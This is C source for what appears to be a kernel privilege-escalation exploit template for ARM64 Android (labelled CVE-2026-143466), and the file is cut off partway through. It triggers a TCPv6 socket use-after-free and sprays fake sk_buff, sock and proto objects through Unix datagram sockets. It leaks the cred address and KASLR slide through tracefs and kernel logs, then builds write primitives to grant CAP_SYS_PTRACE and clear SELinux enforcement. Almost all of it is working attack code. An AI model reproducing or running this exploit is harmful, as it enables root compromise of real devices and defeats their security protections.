#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sys/ptrace.h>
#include <sys/uio.h>
#ifndef NT_PRSTATUS
#define NT_PRSTATUS 1
#endif
#include <sched.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>
#if !defined(__aarch64__)
#error "CVE-2026-143466 Android template is ARM64 (AArch64)-only"
#endif
#include "kernel_params.h"
#define UAR466_BASE_PORT 22000U
#define UAR466_UID_NOBODY 65534U
#define NT 512
#define NCH 16
#define UDS_PAIRS 24
#define PAGE 4096U
/* 16000-byte linear header + 32768-byte order-3 frag (see KP_UDS_HEADER_LEN). */
#define UDS_LEN 48768
#define NWORK 32
static int make_trigger(uint16_t port, int *parent_fd, int *children, int nch)
{
	struct sockaddr_in6 addr6;
	struct sockaddr_in addr4;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	socklen_t len = sizeof(addr4);
	int one = 1;
	int zero = 0;
	int family = AF_INET;
	int lfd = -1;
	int cfd = -1;
	int sfd = -1;
	int wfd = -1;
	int k;
	uint16_t child_port = 0;
	lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0)
		return -1;
	setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	setsockopt(lfd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero));
	memset(&addr6, 0, sizeof(addr6));
	addr6.sin6_family = AF_INET6;
	addr6.sin6_addr = in6addr_any;
	addr6.sin6_port = htons(port);
	if (bind(lfd, (struct sockaddr *)&addr6, sizeof(addr6)) ||
	    listen(lfd, 4))
		goto fail;
	cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	{
		struct in6_addr mapped;
		memset(&mapped, 0, sizeof(mapped));
		mapped.s6_addr16[5] = 0xffff;
		mapped.s6_addr32[3] = htonl(INADDR_LOOPBACK);
		addr6.sin6_addr = mapped;
	}
	if (cfd < 0 || connect(cfd, (struct sockaddr *)&addr6, sizeof(addr6)))
		goto fail;
	sfd = accept(lfd, NULL, NULL);
	if (sfd < 0)
		goto fail;
	close(lfd);
	lfd = -1;
	if (setsockopt(sfd, IPPROTO_IPV6, IPV6_ADDRFORM, &family,
		       sizeof(family))) {
		fprintf(stderr, "[MK] addrform errno=%d\n", errno);
		goto fail;
	}
	if (connect(sfd, &unspec, sizeof(unspec)) && errno != EAFNOSUPPORT &&
	    errno != EINVAL)
		goto fail;
	setsockopt(sfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	if (getsockname(sfd, (struct sockaddr *)&addr4, &len) == 0)
		child_port = ntohs(addr4.sin_port);
	memset(&addr4, 0, sizeof(addr4));
	addr4.sin_family = AF_INET;
	addr4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	addr4.sin_port = htons(child_port);
	if (bind(sfd, (struct sockaddr *)&addr4, sizeof(addr4)) ||
	    listen(sfd, 4))
		goto fail;
	for (k = 0; k < nch; k++) {
		wfd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
		if (wfd < 0 ||
		    connect(wfd, (struct sockaddr *)&addr4, sizeof(addr4)))
			goto fail;
		children[k] = accept(sfd, NULL, NULL);
		close(wfd);
		wfd = -1;
		if (children[k] < 0)
			goto fail;
	}
	close(cfd);
	*parent_fd = sfd;
	return 0;
fail:
	fprintf(stderr, "[MK] fail errno=%d\n", errno);
	if (wfd >= 0)
		close(wfd);
	if (sfd >= 0)
		close(sfd);
	if (cfd >= 0)
		close(cfd);
	if (lfd >= 0)
		close(lfd);
	return -1;
}
static void fill_dgram_pattern(unsigned char *buf, int len, int phase)
{
	const unsigned int offs[4] = {
		KP_OFF_IPV6_PINFO_ACL,
		KP_OFF_IPV6_PINFO_OPT,
		KP_OFF_IPV6_PINFO_PKTOPTIONS,
		KP_OFF_IPV6_PINFO_RXPMTU,
	};
	int j;
	int k;
	memset(buf, 0, (size_t)len);
	for (j = 0; j < KP_TCPV6_OBJECTS_PER_SLAB; j++) {
		for (k = 0; k < 4; k++) {
			unsigned long a = KP_UDS_HEADER_LEN +
					  (unsigned long)j * KP_TCPV6_OBJECT_BYTES +
					  KP_OFF_TCP6_PINFO + offs[k];
			if (a + 8 > (unsigned long)len)
				continue;
			if (phase == 1) {
				uint64_t m = 0x0000000012345678ULL;
				memcpy(buf + a, &m, 8);
			} else if (phase == 3) {
				uint64_t m = (k == 2) ?
					0x0000000012345678ULL : 0ULL;
				memcpy(buf + a, &m, 8);
			} else {
				memset(buf + a, 0, 8);
			}
		}
	}
}
static void dump_slab(const char *tag)
{
	FILE *f = fopen("/proc/slabinfo", "r");
	char line[512];
	if (!f)
		return;
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, "TCPv6 ", 6) || !strncmp(line, "TCP ", 4) ||
		    !strncmp(line, "cred_jar ", 9) ||
		    strstr(line, "32k") || strstr(line, "16k"))
			fprintf(stderr, "[S] %s %s", tag, line);
	}
	fclose(f);
}
static void dump_buddy(const char *tag)
{
	FILE *f = fopen("/proc/buddyinfo", "r");
	char line[512];
	if (!f)
		return;
	while (fgets(line, sizeof(line), f))
		fprintf(stderr, "[B] %s %s", tag, line);
	fclose(f);
}
static int read_klog(char *buf, int cap)
{
	long n;
	memset(buf, 0, (size_t)cap);
	n = syscall(SYS_syslog, 3, buf, cap - 1);
	if (n < 0)
		return -1;
	return (int)n;
}
static int count_sub(const char *s, const char *pat)
{
	const char *p = s;
	size_t l = strlen(pat);
	int c = 0;
	while ((p = strstr(p, pat)) != NULL) {
		c++;
		p += l;
	}
	return c;
}
static unsigned long long parse_last_u64(const char *log, const char *pat)
{
	const char *p = log;
	const char *last = NULL;
	while ((p = strstr(p, pat)) != NULL) {
		last = p;
		p++;
	}
	if (!last)
		return 0;
	return strtoull(last + strlen(pat), NULL, 16);
}
static const unsigned long g_slide_anchors[] = {
	KP_ANCHOR_M_NEXT_CJT,
	KP_ANCHOR_CS_START_CJT,
	KP_ANCHOR_BIT_WAIT_E80,
	KP_ANCHOR_SHOW_MAP_CJT,
	KP_ANCHOR_SHOW_SMAP_CJT,
	KP_ANCHOR_SELINUX_SK_FREE_CJT,
	KP_ANCHOR_MOUNT_LOCK,
	KP_ANCHOR_RENAME_LOCK4,
};

static int find_slide_from_log(const char *log, unsigned long *out)
{
	static const char *const regs[] = {
		"x27: ", "x26: ", "x23: ", "x17: ", "x14: "
	};
	size_t i;
	size_t j;
	for (i = 0; i < sizeof(regs) / sizeof(regs[0]); i++) {
		const char *p = log;
		while ((p = strstr(p, regs[i])) != NULL) {
			unsigned long long v =
				strtoull(p + strlen(regs[i]), NULL, 16);
			for (j = 0; j < sizeof(g_slide_anchors) /
					sizeof(g_slide_anchors[0]); j++) {
				unsigned long d;
				if (v <= g_slide_anchors[j])
					continue;
				d = (unsigned long)(v - g_slide_anchors[j]);
				if (!(d & (KP_KASLR_ALIGN - 1)) &&
				    d <= KP_KASLR_MAX_SLIDE) {
					*out = d;
					return 0;
				}
			}
			p += strlen(regs[i]);
		}
	}
	return -1;
}
static int w_ctl[NWORK][2];
static int w_fd[NWORK];
static void *worker_main(void *opaque)
{
	int i = (int)(long)opaque;
	char c;
	for (;;) {
		int fd;
		if (read(w_ctl[i][0], &c, 1) != 1)
			break;
		fd = w_fd[i];
		w_fd[i] = -1;
		if (fd >= 0)
			close(fd);
	}
	return NULL;
}
static int uds_sv[UDS_PAIRS][2];
static int uds_cnt[UDS_PAIRS];
static int uds_used;
static unsigned char uds_drain[UDS_LEN];
static int uds_send_all(const unsigned char *payload)
{
	int s;
	int total = 0;
	for (s = 0; s < uds_used; s++) {
		int c = uds_cnt[s];
		uds_cnt[s] = 0;
		while (c-- > 0) {
			if (recv(uds_sv[s][0], uds_drain, sizeof(uds_drain), 0) <= 0)
				break;
		}
		while (send(uds_sv[s][1], payload, UDS_LEN, MSG_DONTWAIT) == UDS_LEN) {
			uds_cnt[s]++;
			total++;
		}
	}
	return total;
}
struct dclose_arg {
	int fd;
	int us;
};
static void *dclose_thread(void *arg)
{
	struct dclose_arg *a = arg;
	usleep((useconds_t)a->us);
	close(a->fd);
	return NULL;
}
static void close_via_thread(int fd, int us)
{
	struct dclose_arg *a = malloc(sizeof(*a));
	pthread_t th;
	if (!a)
		return;
	a->fd = fd;
	a->us = us;
	if (pthread_create(&th, NULL, dclose_thread, a) == 0)
		pthread_detach(th);
}
static unsigned char *g_pl;
static unsigned long g_B;
static unsigned long g_slide;
static unsigned long g_cred;
static void build_write_payload(unsigned long target, uint32_t amt)
{
	unsigned long fake1 = g_B + KP_OFF_FAKE_SKB;
	unsigned long foff = KP_UDS_HEADER_LEN + KP_OFF_FAKE_SKB;
	unsigned long sk1 = target - KP_OFF_SOCK_RMEM_ALLOC;
	unsigned long dtor = KP_SOCK_RFREE_JT + g_slide;
	uint32_t one = 1;
	int j;
	memset(g_pl, 0, UDS_LEN);
	memcpy(g_pl + foff + KP_OFF_SKB_TRUESIZE, &amt, 4);
	memcpy(g_pl + foff + KP_OFF_SKB_USERS, &one, 4);
	memcpy(g_pl + foff + KP_OFF_SKB_SK, &sk1, 8);
	memcpy(g_pl + foff + KP_OFF_SKB_DESTRUCTOR, &dtor, 8);
	{
		unsigned long badhead = KP_SKB_BAD_HEAD;
		uint32_t z32 = 0;
		memcpy(g_pl + foff + KP_OFF_SKB_HEAD, &badhead, 8);
		memcpy(g_pl + foff + KP_OFF_SKB_END, &z32, 4);
	}
	for (j = 0; j < KP_TCPV6_OBJECTS_PER_SLAB; j++) {
		unsigned long qj = KP_UDS_HEADER_LEN +
				   (unsigned long)j * KP_TCPV6_OBJECT_BYTES +
				   KP_OFF_TCP6_PINFO;
		if (qj + KP_OFF_IPV6_PINFO_RXPMTU + 8 > UDS_LEN)
			break;
		memcpy(g_pl + qj + KP_OFF_IPV6_PINFO_PKTOPTIONS, &fake1, 8);
	}
}
static void pl_put_u32(size_t off, uint32_t v)
{
	memcpy(g_pl + off, &v, 4);
}

static void pl_put_u64(size_t off, unsigned long v)
{
	memcpy(g_pl + off, &v, 8);
}

/*
 * A fake sk_buff that kfree_skb can release without an Oops:
 * cloned=1, fclone=ORIG, fclone_ref=2, shinfo.dataref=2 (all from the
 * validated RebirthRoot stage B).  The pinfo pktoptions fields point at it.
 */
static void build_safe_skb_common(void)
{
	size_t foff = KP_UDS_HEADER_LEN + KP_OFF_FAKE_SKB;
	size_t shoff = KP_UDS_HEADER_LEN + KP_OFF_FAKE_SHINFO;
	unsigned long fake1 = g_B + KP_OFF_FAKE_SKB;
	int j;

	memset(g_pl, 0, UDS_LEN);
	g_pl[foff + KP_OFF_SKB_CLONED] = 0x05; /* cloned=1, fclone=ORIG */
	g_pl[foff + KP_OFF_SKB_ACTIVE_EXTENSIONS] = 0;    /* active_extensions=0 */
	pl_put_u32(foff + KP_OFF_SKB_END, 0);
	pl_put_u64(foff + KP_OFF_SKB_HEAD, g_B + KP_OFF_FAKE_SHINFO);
	pl_put_u32(foff + KP_OFF_SKB_USERS, 1);
	pl_put_u32(foff + KP_OFF_SKB_FCLONE_REF, 2);          /* sk_buff_fclones.fclone_ref */
	pl_put_u32(shoff + KP_OFF_SKB_SHINFO_DATAREF, 2);           /* skb_shared_info.dataref */
	for (j = 0; j < KP_TCPV6_OBJECTS_PER_SLAB; j++) {
		unsigned long qj = KP_UDS_HEADER_LEN +
			(unsigned long)j * KP_TCPV6_OBJECT_BYTES +
			KP_OFF_TCP6_PINFO;
		memcpy(g_pl + qj + KP_OFF_IPV6_PINFO_PKTOPTIONS, &fake1, 8);
	}
}

/*
 * sock_rfree path with a fake sock/proto.  On 6.6 sock_rfree calls
 * __sk_mem_reduce_allocated(), which subtracts the page count from a
 * per-CPU forward-allocation counter.  Only when that counter crosses
 * -sysctl_mem_pcpu_rsv (256 pages) does it clear the counter and add the
 * negative remainder to proto->memory_allocated with atomic_long.
 * Point per_cpu_fw_alloc at an idle per-CPU debug counter and charge
 * 65536 pages, so the counter must cross the reserve: the negative value
 * is added to target as a 64-bit atomic_long.  With target set to
 * cred->cap_effective this turns 0 into a mask with CAP_SYS_PTRACE set.
 * memory_pressure stays NULL so the reclaim branch is skipped.
 */
static void build_safe_rfree_write(unsigned long target)
{
	size_t foff = KP_UDS_HEADER_LEN + KP_OFF_FAKE_SKB;
	size_t soff = KP_UDS_HEADER_LEN + KP_OFF_FAKE_SOCK;
	size_t poff = KP_UDS_HEADER_LEN + KP_OFF_FAKE_PROTO;

	build_safe_skb_common();
	pl_put_u32(foff + KP_OFF_SKB_TRUESIZE, 0x10000000U);
	pl_put_u64(foff + KP_OFF_SKB_SK, g_B + KP_OFF_FAKE_SOCK);
	pl_put_u64(foff + KP_OFF_SKB_DESTRUCTOR,
		   KP_SOCK_RFREE_JT + g_slide);
	pl_put_u64(soff + KP_OFF_SOCK_SK_PROT, g_B + KP_OFF_FAKE_PROTO);
	pl_put_u32(soff + KP_OFF_SOCK_RMEM_ALLOC, 0x20000000U);
	pl_put_u32(soff + KP_OFF_SOCK_SK_FORWARD_ALLOC, 0U);
	pl_put_u64(poff + KP_OFF_PROTO_MEMORY_ALLOCATED, target);
	pl_put_u64(poff + KP_OFF_PROTO_PER_CPU_FW_ALLOC,
		   KP_PERCPU_KDE_REF_COUNT + g_slide);
}

/*
 * __sock_wfree/sk_wmem_alloc path: subtract truesize=1 from an arbitrary
 * 32-bit word.  The RebirthRoot chain uses exactly this to clear the low
 * byte of selinux_state.enforcing.
 */
static void build_safe_wfree_write(unsigned long target)
{
	size_t foff = KP_UDS_HEADER_LEN + KP_OFF_FAKE_SKB;

	build_safe_skb_common();
	pl_put_u32(foff + KP_OFF_SKB_TRUESIZE, 1);
	pl_put_u64(foff + KP_OFF_SKB_SK,
		   target - KP_OFF_SOCK_SK_WMEM_ALLOC);
	pl_put_u64(foff + KP_OFF_SKB_DESTRUCTOR,
		   KP_SOCK_WFREE_JT + g_slide);
}

static int read_selinux_enforce(void)
{
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
	char c = 0;
	int rc;
	if (fd < 0)
		return -1;
	rc = read(fd, &c, 1) == 1 ? (c == '0' ? 0 : 1) : -1;
	close(fd);
	return rc;
}

static int read_self_cap_field(const char *prefix, unsigned long long *out)
{
	FILE *f = fopen("/proc/self/status", "r");
	char line[512];
	unsigned long long v = 0;
	size_t plen = strlen(prefix);
	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, prefix, plen)) {
			(void)sscanf(line + plen, "%llx", &v);
			break;
		}
	}
	fclose(f);
	*out = v;
	return 0;
}

static int read_self_capeff(unsigned long long *out)
{
	return read_self_cap_field("CapEff:", out);
}

static int read_self_caprm(unsigned long long *out)
{
	return read_self_cap_field("CapPrm:", out);
}

static int tf_write(const char *path, const char *s)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC);
	int rc;
	if (fd < 0)
		return -1;
	rc = (int)write(fd, s, strlen(s));
	if (rc < 0 && errno == EEXIST)
		rc = (int)strlen(s);
	close(fd);
	return rc == (int)strlen(s) ? 0 : -1;
}

static size_t tf_drain_cpu(int cpu, unsigned char *buf, size_t cap)
{
	char path[128];
	int fd;
	size_t total = 0;
	snprintf(path, sizeof(path),
		 "/sys/kernel/tracing/per_cpu/cpu%d/trace_pipe_raw", cpu);
	fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
	if (fd < 0)
		return 0;
	while (total < cap) {
		ssize_t n = read(fd, buf + total, cap - total);
		if (n <= 0)
			break;
		total += (size_t)n;
	}
	close(fd);
	return total;
}

static int kernel_ptr_ok(unsigned long v)
{
	return (v >> 40) == 0xffffffUL;
}

static unsigned long kp_object_bytes_for_modulo(void)
{
	/* Placeholder-safe for compilation; the main guard rejects zero fields. */
	return KP_TCPV6_OBJECT_BYTES ? KP_TCPV6_OBJECT_BYTES : 1UL;
}

static unsigned char *g_trace_buf;
static int g_trace_cpu;
static unsigned long g_map_addr[NT];

/*
 * PFN oracle: page bases of order-3 pages just allocated from buddy by
 * kmem:mm_page_alloc (KP_EVENT_MM_PAGE_ALLOC).  pfn is the arm64
 * linear-map page index,
 * so virt = KP_PAGE_OFFSET + (pfn << 12).
 */
#define ORACLE_CAP 16384
static unsigned long g_oracle_pages[ORACLE_CAP];
static int g_oracle_n;

static void oracle_add(unsigned long page)
{
	int i;
	if (!page || g_oracle_n >= ORACLE_CAP)
		return;
	for (i = 0; i < g_oracle_n; i++)
		if (g_oracle_pages[i] == page)
			return;
	g_oracle_pages[g_oracle_n++] = page;
}

/*
 * kmem:mm_page_alloc pfn is the physical page number.  On arm64 the linear
 * map is PAGE_OFFSET + (pfn << 12) - memstart_addr, where memstart_addr is
 * 1 GiB aligned and randomized by KASLR.  Derive it at runtime by scoring
 * 1 GiB-aligned offsets between known mapped parent page bases and the
 * order-3 pages allocated by the UDS spray.
 */
static unsigned long g_memstart;
static int g_memstart_hits;
static int g_memstart_valid;

static int oracle_has(unsigned long page)
{
	int i;
	for (i = 0; i < g_oracle_n; i++)
		if (g_oracle_pages[i] - g_memstart == page)
			return 1;
	return 0;
}

static int derive_memstart_bases(const unsigned long *bases, int nb,
				 const char *tag)
{
	unsigned long cand[1024];
	int ccnt[1024];
	int nc = 0;
	int i, j, a, b, best = -1;

	for (i = 0; i < nb; i++) {
		unsigned long pg = bases[i];
		if (!pg)
			continue;
		for (j = 0; j < g_oracle_n; j++) {
			unsigned long d = g_oracle_pages[j] - pg;
			if (d & (KP_MEMSTART_ALIGN - 1))
				continue;
			for (a = 0; a < nc; a++)
				if (cand[a] == d)
					break;
			if (a == nc && nc < 1024) {
				cand[nc] = d;
				ccnt[nc] = 0;
				nc++;
			}
			if (a < nc)
				ccnt[a]++;
		}
	}
	for (a = 0; a < nc; a++)
		for (b = a + 1; b < nc; b++)
			if (ccnt[b] > ccnt[a]) {
				unsigned long td = cand[a];
				int tc = ccnt[a];
				cand[a] = cand[b];
				ccnt[a] = ccnt[b];
				cand[b] = td;
				ccnt[b] = tc;
	}
	for (a = 0; a < nc && a < 4; a++)
		fprintf(stderr, "[O] %s memstart cand=%lx count=%d\n",
			tag, cand[a], ccnt[a]);
	fflush(stderr);
	for (a = 0; a < nc && a < 4; a++) {
		if (ccnt[a] >= 3) {
			best = a;
			break;
		}
	}
	if (best < 0)
		return -1;
	/* If two candidates share the top score, reject as ambiguous. */
	if (nc > 1 && ccnt[1] == ccnt[0] && ccnt[0] > 0) {
		fprintf(stderr, "[O] memstart ambiguous\n");
		fflush(stderr);
		return -1;
	}
	g_memstart = cand[best];
	g_memstart_hits = ccnt[best];
	g_memstart_valid = 1;
	fprintf(stderr,
		"[O] memstart (%s)=%lx hits=%d known_pages=%d oracle=%d\n",
		tag, g_memstart, g_memstart_hits, nb, g_oracle_n);
	fflush(stderr);
	return 0;
}

static int derive_memstart(void)
{
	unsigned long bases[NT];
	int nb = 0, i, j;

	for (i = 0; i < NT; i++) {
		unsigned long pg;
		if (!g_map_addr[i])
			continue;
		pg = g_map_addr[i] & ~KP_BASE_MASK;
		for (j = 0; j < nb; j++)
			if (bases[j] == pg)
				break;
		if (j == nb)
			bases[nb++] = pg;
	}
	return derive_memstart_bases(bases, nb, "uds");
}

/*
 * Walk the ftrace ring-buffer raw pages and collect order-3 mm_page_alloc
 * PFN page bases.  pid_filter < 0 accepts every task.  Record length is
 * type_len*4 + 4; type 0 stores length in array[0].
 *
 * 6.6 trace_event_raw_mm_page_alloc: raw record is 44 bytes (type_len 10):
 * pfn at +12, order at +20, padding at +24, gfp_flags at +28 (low 32 bits)
 * and migratetype at +36.  The 5.10 layout had no padding and is not valid
 * for this kernel.
 */
static void collect_page_allocs(const unsigned char *buf, size_t n,
				int32_t pid_filter, int want_order,
				uint32_t want_gfp)
{
	size_t page;
	for (page = 0; page + 4096 <= n; page += 4096) {
		const unsigned char *p = buf + page;
		uint32_t commit;
		size_t off, end;
		memcpy(&commit, p + 8, 4);
		if (commit > 4080)
			continue;
		off = 16;
		end = 16 + commit;
		while (off + 4 <= end) {
			uint32_t hdr, tl;
			size_t total;
			memcpy(&hdr, p + off, 4);
			tl = hdr & 0x1f;
			if (tl == 0) {
				uint32_t dlen;
				if (off + 8 > end)
					break;
				memcpy(&dlen, p + off + 4, 4);
				total = (size_t)dlen + 4;
				if (total < 8 || off + total > end)
					break;
				off += total;
				continue;
			}
			if (tl == 29)
				break; /* padding */
			if (tl == 30 || tl == 31) {
				off += 8; /* time extend / timestamp */
				continue;
			}
			total = (size_t)tl * 4 + 4;
			if (off + total > end)
				break;
			{
				uint16_t eid;
				memcpy(&eid, p + off + 4, 2);
				if (eid == KP_EVENT_MM_PAGE_ALLOC &&
				    total >= 44) {
					int32_t pid, mig;
					uint64_t pfn, gfp64;
					uint32_t order, gfp;
					memcpy(&pid, p + off + 8, 4);
					memcpy(&pfn, p + off + 12, 8);
					memcpy(&order, p + off + 20, 4);
					memcpy(&gfp64, p + off + 28, 8);
					gfp = (uint32_t)gfp64;
					memcpy(&mig, p + off + 36, 4);
					if (order == (uint32_t)want_order &&
					    (pid_filter < 0 || pid == pid_filter) &&
					    (want_gfp == 0 || (gfp == want_gfp && mig == 0)) &&
					    pfn > 0 && pfn < 0x4000000ULL)
						oracle_add(KP_PAGE_OFFSET +
							   ((unsigned long)pfn << 12));
				}
			}
			off += total;
		}
	}
}

/*
 * UDS dgram order-3 frag allocations use
 * GFP_NOWAIT|__GFP_IO|__GFP_FS|__GFP_NOWARN|__GFP_COMP|__GFP_HARDWALL|__GFP_ACCOUNT
 * on migratetype 0; fill KP_UDS_GFP from the target kernel's trace record.
 * Filtering on it excludes task_struct/other slabs allocated by our pid.
 */

/* Discard buffered records before a spray (records go to the raw buffer). */
static void oracle_discard(void)
{
	if (g_trace_buf)
		(void)tf_drain_cpu(g_trace_cpu, g_trace_buf, 64U << 20);
}

/* Drain our pinned CPU and refresh the oracle from a fresh spray. */
static int oracle_collect_for_spray(void)
{
	size_t n;
	g_oracle_n = 0;
	if (!g_trace_buf)
		return 0;
	n = tf_drain_cpu(g_trace_cpu, g_trace_buf, 64U << 20);
	collect_page_allocs(g_trace_buf, n, (int32_t)syscall(SYS_gettid),
			    KP_UDS_ORDER, KP_UDS_GFP);
	return g_oracle_n;
}

static int collect_kmem_alloc_pages(const unsigned char *buf, size_t n,
				    int32_t pid_filter, uint64_t req_filter,
				    unsigned long *out, int max)
{
	int count = 0;
	size_t page;

	for (page = 0; page + 4096 <= n; page += 4096) {
		const unsigned char *p = buf + page;
		uint32_t commit;
		size_t off, end;
		memcpy(&commit, p + 8, 4);
		if (commit > 4080)
			continue;
		off = 16;
		end = 16 + commit;
		while (off + 4 <= end) {
			uint32_t hdr, tl;
			size_t total;
			memcpy(&hdr, p + off, 4);
			tl = hdr & 0x1f;
			if (tl == 0) {
				uint32_t dlen;
				if (off + 8 > end)
					break;
				memcpy(&dlen, p + off + 4, 4);
				total = (size_t)dlen + 4;
				if (total < 8 || off + total > end)
					break;
				off += total;
				continue;
			}
			if (tl == 29)
				break;
			if (tl == 30 || tl == 31) {
				off += 8;
				continue;
			}
			total = (size_t)tl * 4 + 4;
			if (off + total > end)
				break;
			{
				uint16_t eid;
				memcpy(&eid, p + off + 4, 2);
				if (eid == KP_EVENT_KMEM_CACHE_ALLOC && total >= 36) {
					int32_t pid;
					uint64_t ptr, req;
					unsigned long pg;
					int i, found = 0;
					memcpy(&pid, p + off + 8, 4);
					memcpy(&ptr, p + off + 20, 8);
					memcpy(&req, p + off + 28, 8);
					if (pid != pid_filter ||
					    req != req_filter ||
					    !kernel_ptr_ok((unsigned long)ptr))
						goto next_kmem;
					pg = (unsigned long)ptr & ~KP_BASE_MASK;
					for (i = 0; i < count; i++)
						if (out[i] == pg) {
							found = 1;
							break;
						}
					if (!found && count < max)
						out[count++] = pg;
				}
			}
next_kmem:
			off += total;
		}
	}
	return count;
}

static void force_rss_stat_event(void)
{
	void *p = mmap(NULL, 1U << 20, PROT_READ | PROT_WRITE,
		       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

	if (p == MAP_FAILED)
		return;
	memset(p, 0x41, 1U << 20);
	munmap(p, 1U << 20);
}

#define CALIB_TCP6 512
static int g_calib_fds[CALIB_TCP6];
static int g_calib_n;

/*
 * Derive memstart_addr independently from the UDS-overlap being tested.
 * Allocate fresh TCPv6 sockets while tracing kmem_cache_alloc and
 * mm_page_alloc: the kmem pointers give known page bases, the page-allocation
 * records give their PFNs.  True memstart gets one hit per slab page, so it
 * cannot lose to the chance alignments that fooled the UDS-only calibration.
 */
static int calibrate_memstart_sockets(void)
{
	unsigned long bases[NT];
	pid_t tid = (pid_t)syscall(SYS_gettid);
	size_t n;
	int i, nb;

	if (g_memstart_valid)
		return 0;
	if (tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		     "enable_event:kmem:mm_page_alloc") < 0)
		return -1;
	if (tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		     "enable_event:kmem:kmem_cache_alloc") < 0)
		return -1;
	(void)tf_write("/sys/kernel/tracing/tracing_on", "1");
	force_rss_stat_event();
	usleep(20000);
	for (i = 0; i < CALIB_TCP6; i++) {
		int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
		if (fd < 0)
			break;
		g_calib_fds[g_calib_n++] = fd;
	}
	usleep(20000);
	n = tf_drain_cpu(g_trace_cpu, g_trace_buf, 64U << 20);
	g_oracle_n = 0;
	collect_page_allocs(g_trace_buf, n, tid, KP_UDS_ORDER, 0);
	nb = collect_kmem_alloc_pages(g_trace_buf, n, tid,
				      KP_TCPV6_REQ_BYTES, bases, NT);
	fprintf(stderr,
		"[O] socket calibration fds=%d known_pages=%d order3_pfns=%d\n",
		g_calib_n, nb, g_oracle_n);
	fflush(stderr);
	(void)tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		       "!enable_event:kmem:kmem_cache_alloc");
	(void)tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		       "!enable_event:kmem:mm_page_alloc");
	(void)tf_write("/sys/kernel/tracing/tracing_on", "0");
	oracle_discard();
	if (nb < 3 || g_oracle_n < 3)
		return -1;
	if (derive_memstart_bases(bases, nb, "socket") < 0)
		return -1;
	g_oracle_n = 0;
	return 0;
}

/*
 * Arm tracefs, leak the current thread cred with a committed
 * setuid(getuid()) and derive the KASLR slide from the prepare_creds
 * kmem_cache_alloc call site (KP_PREPARE_CREDS_CALLSITE_OFF).  Leaves sock:inet_sock_set_state enabled for
 * the trigger-creation mapping pass.
 */
static int trace_cred_and_slide(unsigned long *cred_out, unsigned long *slide_out)
{
	unsigned long want = (KP_PREPARE_CREDS +
			      KP_PREPARE_CREDS_CALLSITE_OFF) & (KP_KASLR_ALIGN - 1);
	pid_t tid = (pid_t)syscall(SYS_gettid);
	uid_t uid = getuid();
	unsigned long cred = 0, cs = 0;
	int cpu, i, tries;

	if (!g_trace_buf)
		g_trace_buf = malloc(64U << 20);
	if (!g_trace_buf)
		return -1;
	cpu = sched_getcpu();
	if (cpu < 0)
		cpu = 0;
	g_trace_cpu = cpu;
	{
		cpu_set_t set;
		CPU_ZERO(&set);
		CPU_SET(cpu, &set);
		(void)sched_setaffinity(0, sizeof(set), &set);
	}
	if (tf_write("/sys/kernel/tracing/buffer_size_kb", "32768") < 0)
		fprintf(stderr, "[S] buffer_size_kb write failed\n");
	if (tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		     "enable_event:sock:inet_sock_set_state") < 0) {
		fprintf(stderr, "[S] enable sock trigger failed errno=%d\n", errno);
		return -1;
	}
	if (tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		     "enable_event:kmem:kmem_cache_alloc") < 0) {
		fprintf(stderr, "[S] enable kmem trigger failed errno=%d\n", errno);
		return -1;
	}
	if (tf_write("/sys/kernel/tracing/tracing_on", "1") < 0) {
		fprintf(stderr, "[S] tracing_on failed errno=%d\n", errno);
		return -1;
	}
	/*
	 * enable_event only arms both targets when the source rss_stat event
	 * subsequently fires.  A quiet post-boot system may not fault pages in
	 * the retry window, which previously left kmem_cache_alloc disabled
	 * and made the cred leak fail.  Force a small rss_stat event now.
	 */
	force_rss_stat_event();
	for (i = 0; i < 16; i++)
		(void)tf_drain_cpu(i, g_trace_buf, 64U << 20);
	for (tries = 0; tries < 4 && !cred; tries++) {
		size_t n, page;
		(void)tf_drain_cpu(cpu, g_trace_buf, 64U << 20);
		(void)syscall(SYS_setuid, uid);
		usleep(20000);
		n = tf_drain_cpu(cpu, g_trace_buf, 64U << 20);
		for (page = 0; page + 4096 <= n; page += 4096) {
			unsigned char *p = g_trace_buf + page;
			uint32_t commit;
			size_t off;
			memcpy(&commit, p + 8, 4);
			if (commit > 4080)
				continue;
			for (off = 16; off + 4 <= 16 + commit; off += 4) {
				uint32_t hdr;
				uint16_t eid;
				int32_t pid;
				uint64_t rcs, rptr, rreq;
				memcpy(&hdr, p + off, 4);
				if ((hdr & 0x1f) == 0)
					continue;
				if (off + 4 + (size_t)(hdr & 0x1f) * 4 >
				    16 + commit)
					continue;
				memcpy(&eid, p + off + 4, 2);
				if (eid != KP_EVENT_KMEM_CACHE_ALLOC)
					continue;
				memcpy(&pid, p + off + 8, 4);
				if (pid != tid)
					continue;
				memcpy(&rcs, p + off + 12, 8);
				memcpy(&rptr, p + off + 20, 8);
